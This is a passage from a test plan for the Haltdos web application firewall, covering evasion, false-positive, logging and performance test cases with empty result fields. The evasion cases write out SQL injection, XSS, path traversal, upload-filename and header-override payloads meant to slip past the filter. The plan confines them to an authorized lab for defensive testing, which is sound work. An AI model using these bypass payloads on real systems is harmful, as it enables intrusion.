2. `?q=1 UN/**/ION SEL/**/ECT NULL--`.
3. `?q=1/*!50000UNION*/ SELECT NULL--`.
4. `?q=<ScRiPt>alert(1)</sCrIpT>`.
5. `<img src=x OnErRoR=alert(1)>`.

**Expected Result:**
All variants are mitigated.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-158: Evasion: alternative whitespace and separators

**Test Case ID:** WAF-158

**Feature:** Evasion: alternative whitespace and separators

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify tabs, newlines, form feeds, NBSP and `+` separators.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `?q=1%09OR%091=1`, `%0a`, `%0b`, `%0c`, `%0d`, `%a0`.
2. `?q=1+OR+1=1`.
3. Use parentheses: `?q=1)OR(1=1`.
4. Check the backend access/echo log: did the request reach the origin?

**Expected Result:**
All mitigated.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-159: Evasion: Unicode, overlong UTF-8 and %u encoding

**Test Case ID:** WAF-159

**Feature:** Evasion: Unicode, overlong UTF-8 and %u encoding

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify character-set normalization.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `?file=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd`.
2. `?q=%u0027%20OR%20%u0031=%u0031`.
3. Fullwidth characters: `?q=％３Ｃscript％３Ealert(1)`.
4. Send with `Accept-Charset` and `Content-Type: ...;charset=utf-16`.

**Expected Result:**
Variants are mitigated; origin does not interpret them as attacks.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-160: Evasion: HTML entity / JS escape forms (XSS)

**Test Case ID:** WAF-160

**Feature:** Evasion: HTML entity / JS escape forms (XSS)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify detection of obfuscated script payloads.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `?q=&#60;script&#62;alert(1)&#60;/script&#62;`.
2. `?q=<img src=x onerror=&#97;lert(1)>`.
3. `?q=<svg><script>\u0061lert(1)</script>`.
4. `?q=javascript&colon;alert(1)`.
5. `?q=<a href="jav&#x09;ascript:alert(1)">`.

**Expected Result:**
Executable forms are mitigated; inert text may pass (record).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-161: Evasion: null bytes, trailing characters and extension tricks

**Test Case ID:** WAF-161

**Feature:** Evasion: null bytes, trailing characters and extension tricks

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify handling of `%00` and trailing dots/spaces.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `?file=../../etc/passwd%00.png`.
2. `/upload` filename `x.php%00.jpg`, `x.php.`, `x.php::$DATA`.
3. `/admin%00`, `/admin.`

**Expected Result:**
Mitigated or rejected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-162: Evasion: HTTP parameter pollution

**Test Case ID:** WAF-162

**Feature:** Evasion: HTTP parameter pollution

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify payload split across duplicate parameters.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `?q=1' OR&q='1'='1`.
2. `?q[]=1' OR '1'='1`.
3. POST body duplicates with GET duplicates.
4. JSON arrays `{"q":["1' OR","'1'='1"]}`.
5. Check how the origin concatenates duplicates.

**Expected Result:**
Each fragment/combination is mitigated or the origin does not reconstruct an attack.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-163: Evasion: content-type switching

**Test Case ID:** WAF-163

**Feature:** Evasion: content-type switching

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify the same payload is inspected across content types.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. POST SQLi as `application/x-www-form-urlencoded`.
2. Same as `application/json`, `application/xml`, `multipart/form-data`, `text/plain`, `application/x-yaml`, and with no Content-Type.
3. Mismatch: JSON body with urlencoded header.
4. Record which types are not inspected.

**Expected Result:**
All inspected types are mitigated; uninspected types listed as findings.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-164: Evasion: multipart and file-name tricks

**Test Case ID:** WAF-164

**Feature:** Evasion: multipart and file-name tricks

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify multipart parsing edge cases.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. Payload in a non-file multipart field.
2. Payload inside filename with quotes/semicolons.
3. Duplicate `name=` attributes; `filename*=UTF-8''...`.
4. Nonstandard boundary with spaces / CRLF.

**Expected Result:**
Payloads are inspected; ambiguous parses do not allow bypass.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-165: Evasion: chunked encoding, HTTP/1.0 and absolute-URI

**Test Case ID:** WAF-165

**Feature:** Evasion: chunked encoding, HTTP/1.0 and absolute-URI

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify protocol-level variations.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. Send SQLi as chunked body split across chunks (Burp 'Change body encoding' or `curl -H 'Transfer-Encoding: chunked'`).
2. HTTP/1.0 request without Host.
3. `GET http://<host>/search?q=... HTTP/1.1` (absolute URI).
4. Conflicting `Content-Length` and `Transfer-Encoding` (observe only; do not leave the lab).

**Expected Result:**
Payloads detected; malformed framing rejected; no request-smuggling behaviour.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-166: Evasion: path normalization vs URI-based rules

**Test Case ID:** WAF-166

**Feature:** Evasion: path normalization vs URI-based rules

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/firewall_rules

**Objective:** Verify rule URI regex is not bypassed by path variants.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Firewall rule blocking `^/admin`.

**Test Procedure:**

1. `/admin`, `//admin`, `/./admin`, `/ADMIN`, `/admin/`, `/admin;x=1`, `/%61dmin`, `/admin%2f..%2fadmin`, `\admin`.
2. `/public/..%2fadmin`.
3. Query-string trick `/?/admin`.
4. Check the backend access/echo log: did the request reach the origin?

**Expected Result:**
All variants that resolve to /admin on the origin are blocked; compare with origin behaviour.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-167: Evasion: header variations

**Test Case ID:** WAF-167

**Feature:** Evasion: header variations

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify rules based on headers and methods.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. Lower/upper-case header names; duplicate headers; header folding (lab).
2. `X-Original-URL: /admin`, `X-Rewrite-URL: /admin`, `X-HTTP-Method-Override`.
3. `Host` header mismatch and Host with port; `X-Forwarded-Host`.
4. Very long UA with payload at the end.

**Expected Result:**
No bypass of URL/method rules; unusual headers are handled consistently.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-168: Evasion: payload padding / oversized body

**Test Case ID:** WAF-168

**Feature:** Evasion: payload padding / oversized body

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Check that inspection is not skipped after a large benign prefix.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. Place the payload after 8 KB, 64 KB, 1 MB and just under Maximum HTTP Body Size of benign padding.
2. Place the payload in the last parameter of 500 parameters.
3. Same with JSON padding fields.

**Expected Result:**
Payload detected regardless of position, or over-limit request is rejected. Any depth beyond which inspection stops is a finding.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-169: Evasion: JSON-specific encodings

**Test Case ID:** WAF-169

**Feature:** Evasion: JSON-specific encodings

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/json_policy

**Objective:** Verify JSON escaping and structure tricks.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use the same attack target and rule as the corresponding baseline test; record every variant that reaches the origin.

**Test Procedure:**

1. `{"q":"1\u0027 OR \u00271\u0027=\u00271"}`.
2. Duplicate keys with benign first and malicious last.
3. Deeply nested payload within limits.
4. JSON with comments (RELAX mode).

**Expected Result:**
Detected after JSON unescaping; limits enforced.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-170: Evasion: encoded/obfuscated data decoded by the application

**Test Case ID:** WAF-170

**Feature:** Evasion: encoded/obfuscated data decoded by the application

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Document the limits of signature detection for Base64/hex payloads that the app decodes.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin endpoint that base64-decodes a parameter (lab).

**Test Procedure:**

1. Send Base64 of a SQLi/XSS payload.
2. Send hex-encoded payload.
3. Check the origin behaviour and incident events.

**Expected Result:**
Record whether such payloads pass; mitigation requires app-level validation or custom rules.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-171: Evasion: direct-to-origin and alternate path bypass (KB 1068)

**Test Case ID:** WAF-171

**Feature:** Evasion: direct-to-origin and alternate path bypass (KB 1068)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1068

**Objective:** Confirm the origin cannot be reached except via the WAF.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin IP and ports known.

**Test Procedure:**

1. From an external network try `curl http://<origin-ip>/` and common alternate ports.
2. Try the WAF IP with a different `Host` header and with the origin hostname.
3. Try virtual hosts not configured on the WAF.
4. Check firewall rules (KB 1021).

**Expected Result:**
Origin is unreachable directly; unknown hosts get no application content.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 10.2 False-positive tests

#### WAF-172: False positive: natural text with SQL words and apostrophes

**Test Case ID:** WAF-172

**Feature:** False positive: natural text with SQL words and apostrophes

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify legitimate text is not blocked.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Test at LOW, MEDIUM and HIGH paranoia.

**Test Procedure:**

1. Submit names `O'Brien`, `D'Angelo`.
2. Submit sentences: `Select a product from the union of states`, `drop me a line`, `insert coin`, `1 or 2 items`.
3. Submit `--` in a date range `2025--2026`.

**Expected Result:**
All pass at LOW/MEDIUM; record any block at HIGH/UNDER ATTACK with rule IDs.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-173: False positive: rich text / HTML editor content

**Test Case ID:** WAF-173

**Feature:** False positive: rich text / HTML editor content

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify legitimate formatted content.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. App with a WYSIWYG editor.

**Test Procedure:**

1. Submit `<p><b>Hello</b> <a href="https://example.com">link</a></p>`.
2. Submit images with data URIs.
3. Submit code snippets in a forum post (`for (i=0;i<n;i++)`).
4. Compare with sanitising behaviour of the app.

**Expected Result:**
Record blocks; tune with a narrowly scoped Whitelist Rule if the app sanitises server-side.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-174: False positive: API payloads, tokens and encoded data

**Test Case ID:** WAF-174

**Feature:** False positive: API payloads, tokens and encoded data

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/json_policy

**Objective:** Verify JWTs, Base64 images, UUIDs, long cookies and JSON with quotes.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. `Authorization: Bearer <JWT>`.
2. JSON containing escaped quotes and URLs.
3. Base64 PNG in JSON (200 KB).
4. Cookie of 3 KB within limits.

**Expected Result:**
All pass; record limits that block legitimate sizes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-175: False positive: file uploads of legitimate types and names

**Test Case ID:** WAF-175

**Feature:** False positive: file uploads of legitimate types and names

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify normal uploads.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Files: png, jpg, docx, xlsx, pdf, zip; names with spaces/Unicode.

**Test Procedure:**

1. Upload each file.
2. Check the Restricted File Upload list effect (pdf/doc/txt are in the documented default list).
3. Adjust list intentionally and re-test.

**Expected Result:**
Business-required types are allowed after tuning; blocked types are intentional.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-176: False positive: search strings with symbols

**Test Case ID:** WAF-176

**Feature:** False positive: search strings with symbols

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify common search inputs.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. `C++`, `AT&T`, `50% off`, `a|b`, `x=y`, `<3`, `#hashtag`, `file.name.ext`, `../` in a relative-path help topic.
2. URLs as parameters (`?next=https://example.com/a`).

**Expected Result:**
No blocks, except intentionally restricted patterns.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-177: False positive: HAR/log replay of production-like traffic

**Test Case ID:** WAF-177

**Feature:** False positive: HAR/log replay of production-like traffic

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Measure FP rate using recorded legitimate traffic.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Sanitised HAR or access-log replay (e.g. `goreplay`, k6 HAR).

**Test Procedure:**

1. Replay at RECORD mode for 1 h; count RECORD events per rule.
2. Group by rule ID and URI.
3. Decide tuning per rule (whitelist / disable / staged).
4. Replay in MITIGATION after tuning.

**Expected Result:**
FP list produced; post-tuning replay shows zero legitimate blocks.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-178: Regression: tuning does not open a bypass

**Test Case ID:** WAF-178

**Feature:** Regression: tuning does not open a bypass

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/whitelist_rules

**Objective:** After whitelisting a FP, confirm real attacks on the same URI are still caught by other rules.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Completed FP whitelist.

**Test Procedure:**

1. Resend the original FP request (pass).
2. Send an obviously malicious payload to the same URI/parameter.
3. Send attacks to other URIs.

**Expected Result:**
Only the exempted rule/URI combination changes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

# 11. Logging and Monitoring Assessment

#### WAF-179: Log correlation: client -> WAF -> origin

**Test Case ID:** WAF-179

**Feature:** Log correlation: client -> WAF -> origin

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/incidents

**Objective:** Verify one request can be traced across client, WAF incident/access log and origin log.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. NTP synced on all hosts (KB 1056/3001).

**Test Procedure:**

1. Send 10 requests with unique `X-Test-Id` values.
2. Find each in the access logs (LOG) and origin logs.
3. Compare timestamps and time zone.

**Expected Result:**
All 10 are traceable; time skew < 1 s.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-180: Action fidelity: RECORD vs DROP counts

**Test Case ID:** WAF-180

**Feature:** Action fidelity: RECORD vs DROP counts

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/incidents

**Objective:** Verify counts match actions.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send 20 requests: 10 matching a RECORD rule, 10 a DROP rule.
2. Tally incidents by category.
3. Compare with origin hits (expect 10 + legit).

**Expected Result:**
10 RECORD and 10 DROP events; origin saw only RECORD + legitimate requests.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-181: Log completeness under burst

**Test Case ID:** WAF-181

**Feature:** Log completeness under burst

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/incidents

**Objective:** Verify events are not lost for a burst of attacks.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Max 300 attack requests, controlled.

**Test Procedure:**

1. Send 300 identical attack requests at 20/s.
2. Count DROP events.
3. Compare counts via UI, API and syslog.

**Expected Result:**
Incident counts equal the number of attacks (or sampling/aggregation is documented).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-182: Sensitive data in logs

**Test Case ID:** WAF-182

**Feature:** Sensitive data in logs

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/log_rules

**Objective:** Verify logs do not expose secrets.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Test credentials/tokens/cards sent in body, headers, query.

**Test Procedure:**

1. Send login, API token and card test data.
2. Inspect incidents, access logs, syslog and exported reports.
3. Check Log Rule effect only on configured fields.

**Expected Result:**
Configured secrets are masked; others (e.g. tokens in headers) are listed as findings if present.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-183: Log injection resistance

**Test Case ID:** WAF-183

**Feature:** Log injection resistance

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/incidents

**Objective:** Verify CRLF / HTML in request fields does not corrupt logs or UI.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send URL, header and parameter values containing `%0d%0a`, `<script>` and very long strings.
2. View them in Incidents UI and syslog.

**Expected Result:**
Values are escaped/neutralised; no log forging or UI script execution.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-184: Block page reference ID to incident mapping

**Test Case ID:** WAF-184

**Feature:** Block page reference ID to incident mapping

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/troubleshooting/case-9001

**Objective:** Verify the reference ID shown to users leads to the correct incident.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Trigger 5 different blocks; record the displayed IDs.
2. Search/filter each ID in Incidents.
3. Verify it points to the right request.

**Expected Result:**
Each ID maps to exactly one correct event.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-185: Syslog / API parity with UI

**Test Case ID:** WAF-185

**Feature:** Syslog / API parity with UI

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1016

**Objective:** Verify exported events equal UI events.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Syslog and API tokens configured.

**Test Procedure:**

1. Generate 20 events.
2. Compare UI, syslog and API results.

**Expected Result:**
Field values and counts match.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-186: Health, error and alarm events

**Test Case ID:** WAF-186

**Feature:** Health, error and alarm events

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/incidents

**Objective:** Verify ERROR and HEALTH categories and alerts.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Stop an origin; check HEALTH and ERROR events.
2. Return an origin 5xx; check ERROR events.
3. Verify alert delivery if configured (E).

**Expected Result:**
Events appear with server, status, reason and timestamps.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

# 12. Performance and Availability Assessment

Controlled, bounded measurements only. Agree load limits and stop conditions in writing.

#### WAF-187: Baseline latency and throughput: direct vs BYPASS

**Test Case ID:** WAF-187

**Feature:** Baseline latency and throughput: direct vs BYPASS

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Measure the cost of the WAF path without inspection.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Maintenance window; `hey`, `wrk` or `k6`; origin monitoring; max load agreed in writing.

**Test Procedure:**

1. Run 60 s at 20 concurrent users directly against the origin: `hey -z 60s -c 20 http://<origin>/`.
2. Repeat via WAF with Operational Mode BYPASS.
3. Record p50/p95/p99, RPS, errors, CPU/RAM on WAF.

**Expected Result:**
WAF in BYPASS adds small, stable latency; record numbers.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-188: Inspection overhead: RECORD vs MITIGATION

**Test Case ID:** WAF-188

**Feature:** Inspection overhead: RECORD vs MITIGATION

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Measure signature inspection overhead.

